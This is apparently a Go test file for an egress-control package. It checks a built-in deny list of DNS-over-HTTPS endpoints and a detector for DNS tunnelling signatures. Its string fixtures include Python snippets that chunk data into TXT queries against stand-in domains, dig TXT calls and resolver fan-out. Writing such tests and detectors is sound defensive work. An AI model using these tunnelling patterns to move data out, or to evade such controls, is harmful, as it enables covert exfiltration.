package egressallow

import "testing"

// TestIsDoHEndpoint covers the built-in DoH deny list (§36.4): apex + subdomain
// suffix hits, and — critically — lookalike domains must NOT match.
func TestIsDoHEndpoint(t *testing.T) {
	hits := []string{
		"cloudflare-dns.com",
		"mozilla.cloudflare-dns.com", // subdomain of a listed apex
		"dns.google",
		"dns.quad9.net",
		"doh.opendns.com",
		"DNS.GOOGLE", // case-insensitive
	}
	for _, h := range hits {
		if !IsDoHEndpoint(h) {
			t.Fatalf("%q must be a DoH endpoint", h)
		}
	}
	misses := []string{
		"",
		"example.com",
		"notdns.google",               // must NOT match — no dot before the apex
		"evildns.google.evil.example", // suffix must be apex-anchored
		"dns.googled.com",             // lookalike: apex is not a suffix boundary
	}
	for _, h := range misses {
		if IsDoHEndpoint(h) {
			t.Fatalf("%q must NOT be a DoH endpoint", h)
		}
	}
}

// TestDetectTunnelSignatures covers the three signature families and the
// benign-script negative.
func TestDetectTunnelSignatures(t *testing.T) {
	// long-label: 44-char base32-ish label before a TLD.
	long := "import socket\nsocket.gethostbyname('tbs mrp'.replace(' ','')+'.example.com')\n"
	_ = long
	code := "requests.get('http://mq4tjnpvwer3cdszkm6b7hylouixa5290egfh11zqlab.example.com/')"
	sigs := DetectTunnelSignatures(code)
	if len(sigs) == 0 || sigs[0] != "long-label" {
		t.Fatalf("long label must hit long-label, got %v", sigs)
	}
	// txt-loop: dnspython resolver TXT query.
	code = "import dns.resolver\nfor c in chunks:\n    dns.resolver.resolve(c + '.ex.com', 'TXT')"
	sigs = DetectTunnelSignatures(code)
	found := false
	for _, s := range sigs {
		if s == "txt-loop" {
			found = true
		}
	}
	if !found {
		t.Fatalf("dnspython TXT loop must hit txt-loop, got %v", sigs)
	}
	// txt-cli: dig/nslookup with TXT.
	if sigs := DetectTunnelSignatures("import subprocess\nsubprocess.run(['dig', '+short', 'TXT', h])"); len(sigs) == 0 {
		t.Fatalf("dig TXT must hit a signature, got none")
	}
	// resolve-fanout: >=3 enumeration calls.
	code = "import socket\nfor sub in subs:\n    socket.getaddrinfo(sub + '.ex.com', 53)\n    socket.getaddrinfo(sub + '.ex.org', 53)\n    socket.gethostbyname(sub + '.ex.net')"
	sigs = DetectTunnelSignatures(code)
	found = false
	for _, s := range sigs {
		if s == "resolve-fanout" {
			found = true
		}
	}
	if !found {
		t.Fatalf("3 resolver calls must hit resolve-fanout, got %v", sigs)
	}
	// Benign pentest script must be silent.
	benign := "import requests\nr = requests.get('http://target.example.com/login', timeout=10)\nprint(r.status_code)\nimport socket\nsocket.getaddrinfo('target.example.com', 80)"
	if sigs := DetectTunnelSignatures(benign); len(sigs) != 0 {
		t.Fatalf("benign script must not trip signatures, got %v", sigs)
	}
	// Empty input.
	if sigs := DetectTunnelSignatures(""); sigs != nil {
		t.Fatalf("empty input must return nil, got %v", sigs)
	}
}
